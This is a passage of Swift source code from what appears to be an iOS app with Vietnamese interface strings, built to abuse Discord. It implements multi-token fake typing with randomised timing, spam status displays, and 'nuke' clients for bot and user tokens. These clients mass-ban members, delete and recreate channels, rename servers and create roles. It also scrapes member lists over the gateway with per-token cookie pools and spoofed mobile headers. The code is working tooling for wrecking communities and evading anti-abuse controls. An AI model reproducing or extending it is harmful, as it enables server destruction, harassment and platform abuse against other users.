            requiredScopes: [.fakeTyping],
            stopHandler: { [weak self] in self?.stopStandaloneTyping() }
        )
        BackgroundManager.shared.start(tag: "fakeTyping")
        NowPlayingHelper.shared.registerSession(
            NowPlayingSessionState(
                feature: .fakeTyping,
                title: "Fake Typing • #\(channel.displayName)",
                detail: "\(selectedTokens.count) token • Đang khởi chạy...",
                controlsHint: "⏸ Tạm dừng/Tiếp tục Fake Typing",
                isPaused: false,
                elapsedTime: 0,
                duration: 0,
                isLiveStream: true,
                onPlay: { [weak self] in self?.resumeStandaloneTyping() },
                onPause: { [weak self] in self?.pauseStandaloneTyping() },
                onStop: { [weak self] in self?.stopStandaloneTyping() }
            ),
            focus: true
        )

        standaloneTypingTask = Task { [weak self] in
            guard let self = self else { return }
            let parallelOK = await MultiTaskCoordinator.shared.verifyParallelPermissionOnServer(
                group: .fakeTyping,
                displayLabel: "Fake Typing"
            )
            guard parallelOK else {
                self.stopStandaloneTyping()
                return
            }

            let ok = await LicenseManager.shared.authorizeFeature(.fakeTyping)
            guard ok else {
                self.lastError = LicenseManager.shared.lastFeatureLockMessage ?? "Xác thực quyền Fake Typing trên Cloudflare thất bại."
                self.stopStandaloneTyping()
                return
            }

            let maxToks = max(1, RemoteFeatureVault.shared.fakeTypingConfig()?.max_concurrent_tokens ?? 10)
            let activeTokens = Array(selectedTokens.prefix(maxToks))

            await withTaskGroup(of: Void.self) { group in
                for (idx, tok) in activeTokens.enumerated() {
                    group.addTask { [weak self] in
                        guard let self = self else { return }
                        if idx > 0 {
                            try? await Task.sleep(nanoseconds: UInt64(idx) * 300_000_000)
                        }
                        await self.standaloneTypingLoop(token: tok, channelId: channelId, activeCount: activeTokens.count)
                    }
                }
            }

            self.isStandaloneTyping = false
            self.isPausedTyping = false
            BackgroundManager.shared.stop(tag: "fakeTyping")
            NowPlayingHelper.shared.endSession(.fakeTyping)
            MultiTaskCoordinator.shared.unregisterActive(.fakeTyping)
        }
    }

    private func standaloneTypingLoop(token: TokenInfo, channelId: String, activeCount: Int) async {
        var client = DiscordClient(token: token.token, scope: .fakeTyping)
        defer { client.invalidate() }
        var pulses = 0

        while !isTypingCancelled && !Task.isCancelled {
            if isPausedTyping {
                try? await Task.sleep(nanoseconds: 250_000_000)
                continue
            }
            if !LicenseManager.shared.isFeatureUnlocked(.fakeTyping) {
                break
            }
            if !RemoteFeatureVault.shared.hasValidPermit(for: .fakeTyping) {
                await ensurePermitAlive(for: .fakeTyping)
                client.invalidate()
                client = DiscordClient(token: token.token, scope: .fakeTyping)
            }
            if pulses % 10 == 0 {
                BackgroundManager.shared.ensureRunning()
            }

            do {
                try await client.triggerTyping(channelId: channelId)
                pulses += 1
                typingPulseCount += 1
                updateTypingNowPlaying(tokenCount: activeCount)
            } catch {
                if isTypingCancelled || Task.isCancelled { break }
                let nsErr = error as NSError
                if nsErr.code == 401 {
                    lastError = "Token \(token.username) hết hạn (401) — đã ngắt Fake Typing riêng token này."
                    return
                }
                if nsErr.domain == "Security" || !RemoteFeatureVault.shared.hasValidPermit(for: .fakeTyping) {
                    await ensurePermitAlive(for: .fakeTyping)
                    client.invalidate()
                    client = DiscordClient(token: token.token, scope: .fakeTyping)
                }
            }

            let cfgMs = RemoteFeatureVault.shared.fakeTypingConfig()?.refresh_interval_ms ?? 7500
            let clampedMs = min(9500, max(2000, cfgMs))
            let sec = Double(clampedMs) / 1000.0
            let jittered = max(2.0, min(9.5, sec + Double.random(in: -0.4...0.4)))
            do { try await Task.sleep(nanoseconds: UInt64(jittered * 1_000_000_000)) } catch { break }
        }
    }

    func pauseStandaloneTyping() {
        guard isStandaloneTyping else { return }
        isPausedTyping = true
        updateTypingNowPlaying(tokenCount: selectedTokenIds.count, force: true)
    }

    func resumeStandaloneTyping() {
        guard isStandaloneTyping else { return }
        isPausedTyping = false
        updateTypingNowPlaying(tokenCount: selectedTokenIds.count, force: true)
    }

    func stopStandaloneTyping() {
        isTypingCancelled = true
        isPausedTyping = false
        standaloneTypingTask?.cancel()
        standaloneTypingTask = nil
        isStandaloneTyping = false
        BackgroundManager.shared.stop(tag: "fakeTyping")
        NowPlayingHelper.shared.endSession(.fakeTyping)
        MultiTaskCoordinator.shared.unregisterActive(.fakeTyping)
    }

    private func updateTypingNowPlaying(tokenCount: Int, force: Bool = false) {
        let now = Date()
        guard force || now.timeIntervalSince(lastNPUpdate) >= 1.0 else { return }
        lastNPUpdate = now
        NowPlayingHelper.shared.updateSession(
            .fakeTyping,
            title: "\(isPausedTyping ? "Tạm dừng Typing" : "Fake Typing") • #\(typingChannelName)",
            detail: "\(tokenCount) token • \(typingPulseCount) nhịp đang nhập...",
            isPaused: isPausedTyping
        )
    }

    private func updateNowPlaying(force: Bool = false) {
        let now = Date()
        guard force || now.timeIntervalSince(lastNPUpdate) >= 0.5 else { return }
        lastNPUpdate = now
        let titlePrefix = isPausedSending ? "Tạm dừng" : spamMode.displayName
        let modeDetailPart = spamMode == .treoNgon ? " • \(treoNgonLineCount) dòng/tin" : ""
        let typingDetailPart = (useFakeTyping && LicenseManager.shared.isFeatureUnlocked(.fakeTyping)) ? " • Typing" : ""
        NowPlayingHelper.shared.updateSession(
            .spam,
            title: "\(titlePrefix) • #\(activeSpamChannelName)",
            detail: "\(totalSent) tin\(modeDetailPart)\(typingDetailPart) • \(selectedTokenIds.count) token • Delay \(String(format: "%.1fs", delaySeconds))",
            isPaused: isPausedSending
        )
    }

    func hideKeyboard() { UIApplication.shared.sendAction(#selector(UIResponder.resignFirstResponder), to: nil, from: nil, for: nil) }
}

// ==========================================
// MARK: - BOT CLIENT
// ==========================================
class BotClient {
    let session: URLSession
    static var EVERYONE_ALLOW: UInt64 { RemoteFeatureVault.shared.everyoneAllow(scope: .botNuke) }
    init(token: String) {
        let cfg = URLSessionConfiguration.default
        cfg.timeoutIntervalForRequest = 30
        cfg.httpAdditionalHeaders = RemoteFeatureVault.shared.botHeaders(scope: .botNuke, rawToken: token)
        session = URLSession(configuration: cfg)
    }
    private func check(_ res: URLResponse, _ data: Data) throws {
        guard let h = res as? HTTPURLResponse else { throw NSError(domain: "B", code: -1, userInfo: [NSLocalizedDescriptionKey: "No HTTP"]) }
        guard (200...299).contains(h.statusCode) else {
            throw NSError(domain: "B", code: h.statusCode, userInfo: [NSLocalizedDescriptionKey:
                "HTTP \(h.statusCode): \(String(data: data, encoding: .utf8)?.prefix(200) ?? "")"])
        }
    }
    private func requireURL(_ route: KeyPath<RemoteRoutesDTO, String?>, replacements: [String: String] = [:]) throws -> URL {
        guard SecurityGuard.shared.verifyExecutionPermit(),
              let url = RemoteFeatureVault.shared.makeURL(scope: .botNuke, route: route, replacements: replacements) else {
            throw NSError(domain: "B", code: 403, userInfo: [NSLocalizedDescriptionKey: "Chưa xác thực chức năng từ máy chủ."])
        }
        return url
    }
    func validate() async throws -> BotInfo {
        let url = try requireURL(\.me)
        let (d, r) = try await session.data(from: url)
        try check(r, d); return try JSONDecoder().decode(BotInfo.self, from: d)
    }
    func getGuilds() async throws -> [Guild] {
        let url = try requireURL(\.me_guilds)
        let (d, r) = try await session.data(from: url)
        try check(r, d); return try JSONDecoder().decode([Guild].self, from: d)
    }
    func getGuildDetail(_ g: String) async throws -> [String: Any] {
        let url = try requireURL(\.guild, replacements: ["guild_id": g])
        let (d, r) = try await session.data(from: url)
        try check(r, d); return (try JSONSerialization.jsonObject(with: d) as? [String: Any]) ?? [:]
    }
    func getRoles(_ g: String) async throws -> [GuildRole] {
        let url = try requireURL(\.guild_roles, replacements: ["guild_id": g])
        let (d, r) = try await session.data(from: url)
        try check(r, d); return try JSONDecoder().decode([GuildRole].self, from: d)
    }
    func getMember(_ g: String, userId: String) async throws -> BotMember {
        let url = try requireURL(\.guild_member, replacements: ["guild_id": g, "user_id": userId])
        let (d, r) = try await session.data(from: url)
        try check(r, d); return try JSONDecoder().decode(BotMember.self, from: d)
    }
    func getMembers(_ g: String, after: String = "0") async throws -> [BotMember] {
        let url = try requireURL(\.guild_members, replacements: ["guild_id": g, "after": after])
        let (d, r) = try await session.data(from: url)
        try check(r, d); return try JSONDecoder().decode([BotMember].self, from: d)
    }
    func getChannels(_ g: String) async throws -> [Channel] {
        let url = try requireURL(\.guild_channels, replacements: ["guild_id": g])
        let (d, r) = try await session.data(from: url)
        try check(r, d); return try JSONDecoder().decode([Channel].self, from: d)
    }
    func deleteChannel(_ c: String) async throws {
        let url = try requireURL(\.channel, replacements: ["channel_id": c])
        var req = URLRequest(url: url)
        req.httpMethod = "DELETE"
        let (d, r) = try await session.data(for: req); try check(r, d)
    }
    func createChannel(_ g: String, name: String, openEveryone: Bool) async throws -> String? {
        let url = try requireURL(\.guild_channels, replacements: ["guild_id": g])
        var req = URLRequest(url: url)
        req.httpMethod = "POST"
        var p: [String: Any] = ["name": name, "type": 0]
        if openEveryone { p["permission_overwrites"] = [["id": g, "type": 0, "allow": String(BotClient.EVERYONE_ALLOW), "deny": "0"]] }
        req.httpBody = try JSONSerialization.data(withJSONObject: p)
        let (d, r) = try await session.data(for: req); try check(r, d)
        return (try? JSONSerialization.jsonObject(with: d) as? [String: Any])?["id"] as? String
    }
    func sendMessage(_ c: String, content: String) async throws {
        let url = try requireURL(\.channel_messages, replacements: ["channel_id": c])
        var req = URLRequest(url: url)
        req.httpMethod = "POST"; req.httpBody = try JSONSerialization.data(withJSONObject: ["content": content])
        let (d, r) = try await session.data(for: req); try check(r, d)
    }
    func createRole(_ g: String, name: String) async throws {
        let url = try requireURL(\.guild_roles, replacements: ["guild_id": g])
        var req = URLRequest(url: url)
        req.httpMethod = "POST"; req.httpBody = try JSONSerialization.data(withJSONObject: ["name": name])
        let (d, r) = try await session.data(for: req); try check(r, d)
    }
    func renameGuild(_ g: String, newName: String) async throws {
        let url = try requireURL(\.guild, replacements: ["guild_id": g])
        var req = URLRequest(url: url)
        req.httpMethod = "PATCH"; req.httpBody = try JSONSerialization.data(withJSONObject: ["name": newName])
        let (d, r) = try await session.data(for: req); try check(r, d)
    }
    func banMember(_ g: String, userId: String) async throws {
        let url = try requireURL(\.guild_ban, replacements: ["guild_id": g, "user_id": userId])
        var req = URLRequest(url: url)
        req.httpMethod = "PUT"; req.httpBody = try JSONSerialization.data(withJSONObject: ["delete_message_seconds": 0])
        let (d, r) = try await session.data(for: req); try check(r, d)
    }
}

// ==========================================
// MARK: - USER NUKE CLIENT
// ==========================================
class UserNukeClient {
    let token: String
    let scope: FeatureScope
    let session: URLSession
    var everyoneAllow: UInt64 { RemoteFeatureVault.shared.everyoneAllow(scope: scope) }

    init(token: String, scope: FeatureScope = .userNuke) {
        let cleanTok = sanitizeDiscordToken(token)
        self.token = cleanTok
        self.scope = scope
        self.session = DiscordTokenSessionPool.shared.session(for: cleanTok)
    }
    func invalidate() {
        // Session được quản lý bởi DiscordTokenSessionPool để duy trì cookie riêng biệt cho từng token.
    }
    private func makeRequest(url: URL, method: String = "GET", includeContentType: Bool = false) throws -> URLRequest {
        guard !token.isEmpty else {
            throw NSError(domain: "UN", code: 401, userInfo: [NSLocalizedDescriptionKey: "Token trống hoặc không hợp lệ."])
        }
        let headers = RemoteFeatureVault.shared.mobileHeaders(
            scope: scope,
            token: token,
            includeContentType: includeContentType
        )
        let hasAuth = headers.contains { $0.key.caseInsensitiveCompare("Authorization") == .orderedSame && !$0.value.isEmpty }
        guard hasAuth else {
            throw NSError(domain: "UN", code: 403, userInfo: [NSLocalizedDescriptionKey: "Chưa xác thực chức năng từ máy chủ."])
        }
        var req = URLRequest(url: url)
        req.httpMethod = method
        req.timeoutInterval = 30
        req.assumesHTTP3Capable = false
        for (hk, hv) in headers {
            req.setValue(hv, forHTTPHeaderField: hk)
        }
        DiscordTokenSessionPool.shared.applyCookies(to: &req, for: token)
        return req
    }
    private func execute(_ req: URLRequest) async throws -> (Data, URLResponse) {
        let (d, r) = try await session.data(for: req)
        DiscordTokenSessionPool.shared.ingestResponse(r, for: token)
        return (d, r)
    }
    private func check(_ res: URLResponse, _ data: Data) throws {
        guard let h = res as? HTTPURLResponse else { throw NSError(domain: "UN", code: -1, userInfo: [NSLocalizedDescriptionKey: "No HTTP"]) }
        guard (200...299).contains(h.statusCode) else {
            throw NSError(domain: "UN", code: h.statusCode, userInfo: [NSLocalizedDescriptionKey:
                "HTTP \(h.statusCode): \(String(data: data, encoding: .utf8)?.prefix(200) ?? "")"])
        }
    }
    private func requireURL(_ route: KeyPath<RemoteRoutesDTO, String?>, replacements: [String: String] = [:]) throws -> URL {
        guard SecurityGuard.shared.verifyExecutionPermit(),
              let url = RemoteFeatureVault.shared.makeURL(scope: scope, route: route, replacements: replacements) else {
            throw NSError(domain: "UN", code: 403, userInfo: [NSLocalizedDescriptionKey: "Chưa xác thực chức năng từ máy chủ."])
        }
        return url
    }
    func validate() async throws -> DiscordUser {
        let gwVerifier = DiscordGatewayAccountVerifier(token: token, scope: scope)
        do {
            let verified = try await gwVerifier.verify()
            return verified.user
        } catch {
            if isDefinitiveDiscordTokenDeath(error) {
                throw NSError(domain: "UN", code: (error as NSError).code, userInfo: [NSLocalizedDescriptionKey: error.localizedDescription])
            }
        }
        let url = try requireURL(\.me)
        await DiscordTokenSessionPool.shared.ensureWarmedUp(for: token, scope: scope)
        var attempts = 0
        while attempts < 3 {
            attempts += 1
            let req = try makeRequest(url: url, method: "GET", includeContentType: false)
            let (d, r) = try await execute(req)
            if let h = r as? HTTPURLResponse, h.statusCode == 429, attempts < 3 {
                var retrySec: Double = 1.5
                if let j = try? JSONSerialization.jsonObject(with: d) as? [String: Any],
                   let num = (j["retry_after"] as? Double) ?? (j["retry_after"] as? NSNumber)?.doubleValue {
                    retrySec = num
                }
                let wait = min(max(retrySec, 0.5), 12.0) + 0.35
                try await Task.sleep(nanoseconds: UInt64(wait * 1_000_000_000))
                continue
            }
            try check(r, d)
            return try JSONDecoder().decode(DiscordUser.self, from: d)
        }
        throw NSError(domain: "UN", code: 429, userInfo: [NSLocalizedDescriptionKey: "HTTP 429: Rate limit"])
    }
    func getGuildsWithPerms() async throws -> [NukeGuild] {
        let url = try requireURL(\.me_guilds)
        await DiscordTokenSessionPool.shared.ensureWarmedUp(for: token, scope: scope)
        let req = try makeRequest(url: url, method: "GET", includeContentType: false)
        let (d, r) = try await execute(req)
        try check(r, d); return try JSONDecoder().decode([NukeGuild].self, from: d)
    }
    func getGuildDetail(_ g: String) async throws -> [String: Any] {
        let url = try requireURL(\.guild, replacements: ["guild_id": g])
        let req = try makeRequest(url: url, method: "GET", includeContentType: false)
        let (d, r) = try await execute(req)
        try check(r, d); return (try JSONSerialization.jsonObject(with: d) as? [String: Any]) ?? [:]
    }
    func getRoles(_ g: String) async throws -> [GuildRole] {
        let url = try requireURL(\.guild_roles, replacements: ["guild_id": g])
        let req = try makeRequest(url: url, method: "GET", includeContentType: false)
        let (d, r) = try await execute(req)
        try check(r, d); return try JSONDecoder().decode([GuildRole].self, from: d)
    }
    func getMember(_ g: String, uid: String) async throws -> BotMember {
        let url = try requireURL(\.guild_member, replacements: ["guild_id": g, "user_id": uid])
        let req = try makeRequest(url: url, method: "GET", includeContentType: false)
        let (d, r) = try await execute(req)
        try check(r, d); return try JSONDecoder().decode(BotMember.self, from: d)
    }
    func getChannels(_ g: String) async throws -> [Channel] {
        let url = try requireURL(\.guild_channels, replacements: ["guild_id": g])
        let req = try makeRequest(url: url, method: "GET", includeContentType: false)
        let (d, r) = try await execute(req)
        try check(r, d); return try JSONDecoder().decode([Channel].self, from: d)
    }
    func deleteChannel(_ c: String) async throws {
        let url = try requireURL(\.channel, replacements: ["channel_id": c])
        let req = try makeRequest(url: url, method: "DELETE", includeContentType: false)
        let (d, r) = try await execute(req); try check(r, d)
    }
    func createChannel(_ g: String, name: String, openEveryone: Bool) async throws -> String? {
        let url = try requireURL(\.guild_channels, replacements: ["guild_id": g])
        var req = try makeRequest(url: url, method: "POST", includeContentType: true)
        var p: [String: Any] = ["name": name, "type": 0]
        if openEveryone { p["permission_overwrites"] = [["id": g, "type": 0, "allow": String(everyoneAllow), "deny": "0"]] }
        req.httpBody = try JSONSerialization.data(withJSONObject: p)
        let (d, r) = try await execute(req); try check(r, d)
        return (try? JSONSerialization.jsonObject(with: d) as? [String: Any])?["id"] as? String
    }
    func sendMessage(_ c: String, content: String) async throws {
        let url = try requireURL(\.channel_messages, replacements: ["channel_id": c])
        var req = try makeRequest(url: url, method: "POST", includeContentType: true)
        req.httpBody = try JSONSerialization.data(withJSONObject: ["content": content])
        let (d, r) = try await execute(req); try check(r, d)
    }
    func createRole(_ g: String, name: String) async throws {
        let url = try requireURL(\.guild_roles, replacements: ["guild_id": g])
        var req = try makeRequest(url: url, method: "POST", includeContentType: true)
        req.httpBody = try JSONSerialization.data(withJSONObject: ["name": name])
        let (d, r) = try await execute(req); try check(r, d)
    }
    func renameGuild(_ g: String, newName: String) async throws {
        let url = try requireURL(\.guild, replacements: ["guild_id": g])
        var req = try makeRequest(url: url, method: "PATCH", includeContentType: true)
        req.httpBody = try JSONSerialization.data(withJSONObject: ["name": newName])
        let (d, r) = try await execute(req); try check(r, d)
    }
    func banMember(_ g: String, uid: String) async throws {
        let url = try requireURL(\.guild_ban, replacements: ["guild_id": g, "user_id": uid])
        var req = try makeRequest(url: url, method: "PUT", includeContentType: true)
        req.httpBody = try JSONSerialization.data(withJSONObject: ["delete_message_seconds": 0])
        let (d, r) = try await execute(req); try check(r, d)
    }

    func fetchMembersWS(guildId: String,
                        onMember: @escaping ([String: Any]) -> Void,
                        onProgress: @escaping (Int) -> Void) async throws {
        let channels = try await getChannels(guildId)
        guard let ref = channels.first(where: { $0.type == 0 || $0.type == 5 })?.id else { return }
        let detail = try await getGuildDetail(guildId)
        let total = (detail["approximate_member_count"] as? Int) ?? (detail["member_count"] as? Int) ?? 1000

        guard SecurityGuard.shared.verifyExecutionPermit(),
              let url = RemoteFeatureVault.shared.gatewayURL(scope: scope) else { return }
        // Dùng WebSocket URLSession chia sẻ cookie jar riêng của chính token này (không trộn giữa nhiều tài khoản)
        let wsSession = DiscordTokenSessionPool.shared.makeWebSocketSession(for: token, delegate: nil)
        var gwReq = URLRequest(url: url)
        gwReq.assumesHTTP3Capable = false
        for (k, v) in RemoteFeatureVault.shared.webSocketHandshakeHeaders(scope: scope) {
            gwReq.setValue(v, forHTTPHeaderField: k)
        }
        DiscordTokenSessionPool.shared.applyCookies(to: &gwReq, for: token)
        let ws = wsSession.webSocketTask(with: gwReq)
        ws.maximumMessageSize = 64 * 1024 * 1024
        ws.resume()
        defer {
            ws.cancel(with: .goingAway, reason: nil)
            wsSession.invalidateAndCancel()
        }

        guard case .string(let hs) = try await ws.receive(),
              let hd = hs.data(using: .utf8),
              let hello = try? JSONSerialization.jsonObject(with: hd) as? [String: Any],
              let hbi = (hello["d"] as? [String: Any])?["heartbeat_interval"] as? Int else { return }
        let hbInt = max(5.0, Double(hbi) / 1000.0)

        let hbTask = Task {
            let initialJitter = hbInt * Double.random(in: 0.25...0.85)
            try? await Task.sleep(nanoseconds: UInt64(initialJitter * 1_000_000_000))
            while !Task.isCancelled {
                try? await ws.send(.string("{\"op\":1,\"d\":null}"))
                try? await Task.sleep(nanoseconds: UInt64(hbInt * 1_000_000_000))
            }
        }
        defer { hbTask.cancel() }

        guard let identify = RemoteFeatureVault.shared.gatewayIdentifyPayload(scope: scope, token: token) else { return }
        let idData = try JSONSerialization.data(withJSONObject: identify)
        try await ws.send(.string(String(data: idData, encoding: .utf8)!))

        var ready = false; var att = 0
        while !ready && att < 50 {
            att += 1
            if case .string(let s) = try await ws.receive(),
               let d = try? JSONSerialization.jsonObject(with: s.data(using: .utf8)!) as? [String: Any] {
                if (d["t"] as? String) == "READY" { ready = true }
                if (d["op"] as? Int) == 9 { throw NSError(domain: "WS", code: 9, userInfo: [NSLocalizedDescriptionKey: "Invalid Session"]) }
            }
        }
        guard ready else { return }

        var seen = Set<String>()
        var start = 0, end = 99
        var empty = 0
        let maxIter = max(50, total / 100 + 20); var iter = 0

        while empty < 2 && iter < maxIter && !Task.isCancelled {
            iter += 1
            let req: [String: Any] = ["op": 14, "d": [
                "guild_id": guildId, "channels": [ref: [[start, end]]], "threads": false, "typing": true
            ]]
            let rData = try JSONSerialization.data(withJSONObject: req)
            try await ws.send(.string(String(data: rData, encoding: .utf8)!))

            var gotNew = false
            let deadline = Date().addingTimeInterval(3.0)
            while Date() < deadline && !Task.isCancelled {
                let rTask = Task { try await ws.receive() }
                let tTask = Task { try? await Task.sleep(nanoseconds: 3_000_000_000); rTask.cancel() }
                defer { tTask.cancel() }
                do {
                    let msg = try await rTask.value
                    if case .string(let s) = msg,
                       let d = try? JSONSerialization.jsonObject(with: s.data(using: .utf8)!) as? [String: Any],
                       (d["t"] as? String) == "GUILD_MEMBER_LIST_UPDATE",
                       let dd = d["d"] as? [String: Any], let ops = dd["ops"] as? [[String: Any]] {
                        for op in ops {
                            let ot = op["op"] as? String
                            let items: [[String: Any]]
                            if ot == "SYNC" { items = op["items"] as? [[String: Any]] ?? [] }
                            else if ot == "UPDATE" { items = (op["item"] as? [String: Any]).map { [$0] } ?? [] }
                            else { continue }
                            for item in items {
                                if let m = item["member"] as? [String: Any],
                                   let u = m["user"] as? [String: Any],
                                   let uid = u["id"] as? String, !seen.contains(uid) {
                                    seen.insert(uid); gotNew = true; onMember(m)
                                }
                            }
                        }
                        onProgress(seen.count)
                        if seen.count >= total { return }
                        if gotNew { break }
                    }
                } catch { break }
            }
            empty = gotNew ? 0 : empty + 1
            start += 100; end += 100
            try? await Task.sleep(nanoseconds: 150_000_000)
        }
    }

    func fetchMembersHTTP(guildId: String,
                          onMember: @escaping ([String: Any]) -> Void,
                          onProgress: @escaping (Int) -> Void) async {
        var after = "0"; var count = 0
        while !Task.isCancelled {
            do {
                let url = try requireURL(\.guild_members, replacements: ["guild_id": guildId, "after": after])
                let req = try makeRequest(url: url, method: "GET", includeContentType: false)
                let (d, r) = try await execute(req)
                guard let h = r as? HTTPURLResponse, h.statusCode == 200 else { return }
                guard let arr = try? JSONSerialization.jsonObject(with: d) as? [[String: Any]], !arr.isEmpty else { return }
                for m in arr { onMember(m) }
                count += arr.count; onProgress(count)
                if arr.count < 1000 { return }
                if let lastUser = arr.last?["user"] as? [String: Any], let lastId = lastUser["id"] as? String {
                    after = lastId
                }
                try? await Task.sleep(nanoseconds: 500_000_000)
            } catch { return }
        }
    }
}

// ==========================================
// MARK: - BOT MANAGER
// ==========================================
@MainActor
class BotManager: ObservableObject {
    @Published var config: BotConfig? = nil { didSet { saveConfig() } }
    @Published var isCheckingToken = false
    @Published var tokenError: String?
    @Published var botGuilds: [Guild] = []
    @Published var isLoadingGuilds = false
    @Published var isNuking = false
    @Published var nukeLog: [String] = []
    @Published var banSuccess = 0
    @Published var banFailed = 0
    @Published var channelsDeleted = 0
    @Published var channelsCreated = 0
    @Published var messagesSent = 0
    @Published var rolesCreated = 0
    @Published var currentPhase = ""
    @Published var phaseProgress: Double = 0
    private var isCancelled = false
    private let key = "BotConfigV1"
    private var client: BotClient? { config.map { BotClient(token: $0.token) } }

    init() { loadConfig() }
    private func saveConfig() {
        if let c = config, let d = try? JSONEncoder().encode(c) { UserDefaults.standard.set(d, forKey: key) }
        else { UserDefaults.standard.removeObject(forKey: key) }
    }
    private func loadConfig() {
        if let d = UserDefaults.standard.data(forKey: key),
           let c = try? JSONDecoder().decode(BotConfig.self, from: d) {
            config = c
        }
    }
    func setToken(_ s: String) async {
        let c = s.trimmingCharacters(in: .whitespacesAndNewlines)
        guard !c.isEmpty else { return }
        isCheckingToken = true; tokenError = nil
        guard await LicenseManager.shared.authorizeFeature(.botNuke) else {
            tokenError = "Xác thực bản quyền thất bại."
            isCheckingToken = false
            return
        }
        do {
            let i = try await BotClient(token: c).validate()
            guard i.bot == true else { tokenError = "Không phải bot token"; isCheckingToken = false; return }
            let raw = c.replacingOccurrences(of: "Bot ", with: "", options: .caseInsensitive)
            config = BotConfig(token: raw, username: i.username, userId: i.id, avatarHash: i.avatar, discriminator: i.discriminator)
            await loadGuilds()
        } catch { tokenError = error.localizedDescription }
        isCheckingToken = false
    }
    func removeConfig() { config = nil; botGuilds = []; nukeLog = [] }
    func loadGuilds() async {
        guard config != nil else { return }
        isLoadingGuilds = true
        guard await LicenseManager.shared.authorizeFeature(.botNuke), let c = client else {
            isLoadingGuilds = false
            return
        }
        do { botGuilds = try await c.getGuilds().sorted { $0.name < $1.name }; tokenError = nil }
        catch { tokenError = error.localizedDescription }
        isLoadingGuilds = false
    }
    func stopNuke() { isCancelled = true }
    private func log(_ m: String) { nukeLog.append(m); if nukeLog.count > 800 { nukeLog.removeFirst(nukeLog.count - 800) } }
    private func reset() { banSuccess = 0; banFailed = 0; channelsDeleted = 0; channelsCreated = 0; messagesSent = 0; rolesCreated = 0; phaseProgress = 0 }

    func runNuke(guild: Guild, options: NukeConfig) async {
        guard config != nil else { return }
        guard MultiTaskCoordinator.shared.preflightStart(group: .botNuke, displayLabel: "Bot Nuke") else {
            return
        }
        guard await MultiTaskCoordinator.shared.verifyParallelPermissionOnServer(group: .botNuke, displayLabel: "Bot Nuke") else {
            return
        }
        guard await LicenseManager.shared.authorizeFeature(.botNuke), let c = client else {
            tokenError = "Xác thực bản quyền thất bại."
            return
        }
        isNuking = true; isCancelled = false; nukeLog = []; reset()
        MultiTaskCoordinator.shared.registerActive(
            .botNuke,
            label: "Bot Nuke",
            requiredScopes: [.botNuke],
            stopHandler: { [weak self] in self?.stopNuke() }
        )
        defer {
            MultiTaskCoordinator.shared.unregisterActive(.botNuke)
        }
        BackgroundManager.shared.start(tag: "botNuke")
        NowPlayingHelper.shared.registerSession(
            NowPlayingSessionState(
                feature: .botNuke,
                title: "Bot Nuke • \(guild.name)",
                detail: "Đang khởi chạy...",
                controlsHint: "⏸ Dừng Bot Nuke • ◀◀/▶▶ Chuyển tác vụ",
                isPaused: false,
                elapsedTime: 0,
                duration: 100,
                isLiveStream: false,
                onPause: { [weak self] in self?.stopNuke() },
                onStop: { [weak self] in self?.stopNuke() }
            ),
            focus: true
        )
        let gid = guild.id
        log("Bắt đầu nuke: \(guild.name)")
        let totalSteps = options.stepOrder.filter { options.enabledSteps.contains($0) }.count
        var stepDone = 0

        for step in options.stepOrder {
            if isCancelled { break }
            guard options.enabledSteps.contains(step) else { continue }
            currentPhase = step.rawValue
            phaseProgress = totalSteps > 0 ? Double(stepDone) / Double(totalSteps) : 0
            log("--- \(step.rawValue) ---")
            NowPlayingHelper.shared.updateSession(
                .botNuke,
                title: "Bot Nuke • \(step.rawValue)",
                detail: "\(banSuccess) ban • \(channelsDeleted) xoá • \(channelsCreated) tạo",
                elapsedTime: phaseProgress * 100.0,
                duration: 100.0,
                isLiveStream: false
            )
            switch step {
            case .massBan: await doMassBan(c, gid, options: options)
            case .deleteChannels: await doDeleteChannels(c, gid, options: options)
            case .renameGuild:
                if !options.newGuildName.isEmpty {
                    do { try await c.renameGuild(gid, newName: options.newGuildName); log("  Đổi tên OK") }
                    catch { log("  Lỗi: \(error.localizedDescription)") }
                }
            case .createRoles:
                rolesCreated = await doCreateRoles(c, gid, options: options)
                log("  Role đã tạo: \(rolesCreated)")
            case .createChannels:
                let (cc, ss) = await doCreateChannels(c, gid, options: options)
                channelsCreated = cc; messagesSent = ss
                log("  Kênh đã tạo: \(cc), tin đã gửi: \(ss)")
            }
            stepDone += 1
        }
        currentPhase = isCancelled ? "Đã dừng" : "Hoàn tất"
        phaseProgress = 1.0
        log(isCancelled ? "Đã dừng" : "XONG")
        log("=== TỔNG KẾT ===")
        log("Ban: \(banSuccess) OK / \(banFailed) FAIL")
        log("Xóa kênh: \(channelsDeleted)")
        log("Tạo kênh: \(channelsCreated)")
        log("Tin nhắn: \(messagesSent)")
        log("Role: \(rolesCreated)")
        isNuking = false
        BackgroundManager.shared.stop(tag: "botNuke")
        NowPlayingHelper.shared.endSession(.botNuke)
    }

    private func doMassBan(_ c: BotClient, _ gid: String, options: NukeConfig) async {
        guard let cfg = config else { return }
        do {
            let detail = try await c.getGuildDetail(gid)
            let ownerId = detail["owner_id"] as? String
            let botMember = try await c.getMember(gid, userId: cfg.userId)
            let roles = try await c.getRoles(gid)
            let roleMap = Dictionary(uniqueKeysWithValues: roles.map { ($0.id, $0) })
            let botMax = (botMember.roles ?? []).compactMap { roleMap[$0]?.position }.max() ?? 0
            log("  Bot role pos: \(botMax)")
            guard botMax > 0 else { log("  Bot role quá thấp"); return }
            var after = "0"
            while !isCancelled {
                let members: [BotMember]
                do { members = try await c.getMembers(gid, after: after) }
                catch {
                    log("  Lỗi: \(error.localizedDescription)")
                    if error.localizedDescription.contains("403") { log("  Bật SERVER MEMBERS INTENT") }
                    return
                }
                if members.isEmpty { break }
                for m in members {
                    if isCancelled { break }
                    guard let uid = m.user?.id else { continue }
                    if uid == cfg.userId || uid == ownerId || m.user?.bot == true { continue }
                    let pos = (m.roles ?? []).compactMap { roleMap[$0]?.position }.max() ?? 0
                    if pos >= botMax { continue }
                    do { try await c.banMember(gid, userId: uid); banSuccess += 1 }
                    catch { banFailed += 1 }
                    if options.banDelay > 0 {
                        try? await Task.sleep(nanoseconds: UInt64(options.banDelay * 1_000_000_000))
                    }
                    if (banSuccess + banFailed) % 10 == 0 {
                        log("  Ban: \(banSuccess) OK / \(banFailed) FAIL")
                    }
                }
                if members.count < 1000 { break }
                after = members.last?.user?.id ?? after
                try? await Task.sleep(nanoseconds: 500_000_000)
            }
            log("  Ban xong: \(banSuccess) OK / \(banFailed) FAIL")
        } catch { log("  Lỗi mass ban: \(error.localizedDescription)") }
    }

    private func doDeleteChannels(_ c: BotClient, _ gid: String, options: NukeConfig) async {
        do {
